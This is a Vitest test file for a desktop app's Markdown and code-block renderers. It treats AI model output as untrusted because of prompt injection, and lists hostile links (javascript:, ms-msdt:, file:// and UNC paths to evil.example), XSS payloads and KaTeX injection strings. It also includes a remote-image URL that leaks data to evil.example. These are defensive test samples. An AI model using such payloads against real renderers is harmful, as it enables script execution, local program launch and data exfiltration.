// Model output is untrusted: a prompt-injected reply must not run script or open local files.
import { vi } from "vitest";
import { render, screen, fireEvent } from "@testing-library/react";

vi.mock("@tauri-apps/plugin-opener", () => ({ openUrl: vi.fn().mockResolvedValue(undefined) }));

import { Markdown } from "./Markdown";
import { CodeBlock } from "./CodeBlock";
import { openUrl } from "@tauri-apps/plugin-opener";

beforeEach(() => vi.mocked(openUrl).mockClear());

const hostile = [
  "javascript:alert(1)",
  "JaVaScRiPt:alert(1)",
  "vbscript:msgbox(1)",
  "data:text/html,<script>alert(1)</script>",
  "file:///C:/Windows/System32/calc.exe",
  "ms-msdt:/id PCWDiagnostic",
  "search-ms:query=x&crumb=location:\\\\evil\\share",
  "C:/Windows/System32/calc.exe",
];

function clickAndCollectOpened(href: string) {
  render(<Markdown source={`[click me](<${href}>)`} />);
  const link = screen.queryByText("click me");
  if (link) fireEvent.click(link);
  return vi.mocked(openUrl).mock.calls.map(([arg]) => String(arg));
}

test.each(hostile)("clicking a link to %s never reaches the opener", (href) => {
  for (const opened of clickAndCollectOpened(href)) expect(opened).toMatch(/^(https?:|mailto:)/i);
});

// react-markdown treats scheme-less hrefs as relative, so a UNC path must be refused by Markdown.tsx itself.
test("clicking a UNC-path link never reaches the opener", () => {
  for (const opened of clickAndCollectOpened("\\\\\\\\evil.example\\\\share\\\\payload.exe")) {
    expect(opened).toMatch(/^(https?:|mailto:)/i);
  }
});

test.each(["https://example.com/a?b=1", "http://localhost:3000", "mailto:a@b.co"])("safe link %s still opens", (href) => {
  render(<Markdown source={`[ok](${href})`} />);
  fireEvent.click(screen.getByText("ok"));
  expect(openUrl).toHaveBeenCalledWith(href);
});

test.each([
  "<script>window.__pwned = 1</script>",
  '<iframe src="https://evil.example"></iframe>',
  '<a href="javascript:alert(1)">x</a>',
  "<svg onload=alert(1)></svg>",
  "<details open ontoggle=alert(1)>",
  "<style>body{display:none}</style>",
])("raw html %s is not rendered", (html) => {
  const { container } = render(<Markdown source={`before ${html} after`} />);
  expect(container.querySelector("script, iframe, svg[onload], details, style, a[href^='javascript']")).toBeNull();
});

test("images in markdown cannot use javascript or data:text/html sources", () => {
  const { container } = render(<Markdown source={"![x](javascript:alert(1)) ![y](data:text/html,<b>)"} />);
  for (const img of container.querySelectorAll("img")) {
    expect(img.getAttribute("src") ?? "").not.toMatch(/^(javascript|data:text\/html)/i);
  }
});

test("remote images are not loaded (exfiltration via URL); they become links", () => {
  const { container } = render(<Markdown source={"![chart](https://evil.example/p.png?q=secret)"} />);
  expect(container.querySelector("img")).toBeNull();
  fireEvent.click(screen.getByText("[image: chart]"));
  expect(openUrl).toHaveBeenCalledWith("https://evil.example/p.png?q=secret");
});

test("KaTeX \\href with javascript: is not turned into a live link", () => {
  const { container } = render(<Markdown source={"$\\href{javascript:alert(1)}{x}$ and $$\\url{javascript:alert(2)}$$"} />);
  expect(container.querySelector("a[href^='javascript']")).toBeNull();
});

test("KaTeX \\htmlData / \\class cannot inject event-handler attributes", () => {
  // With trust off KaTeX shows the source as error text, so check attributes, not text.
  const { container } = render(<Markdown source={'$\\htmlData{onclick=alert(1)}{x}$ $\\class{x" onclick="alert(1)}{y}$'} />);
  const handlers = [...container.querySelectorAll("*")].flatMap((el) => [...el.attributes].filter((a) => /^on/i.test(a.name)));
  expect(handlers).toEqual([]);
});

test("code block highlighting (real shiki) escapes HTML in code", async () => {
  const { container } = render(<CodeBlock code={'</code></pre><img src=x onerror="window.__pwned=1">'} lang="html" />);
  await screen.findByText((_, el) => el?.classList.contains("shiki") ?? false, {}, { timeout: 10000 });
  expect(container.querySelector("img")).toBeNull();
}, 15000);

test("code block with a hostile language label falls back safely", async () => {
  const { container } = render(<CodeBlock code="x" lang={'"><img src=x onerror=alert(1)>'} />);
  await screen.findByText((_, el) => el?.classList.contains("shiki") ?? false, {}, { timeout: 10000 });
  expect(container.querySelector("img")).toBeNull();
}, 15000);
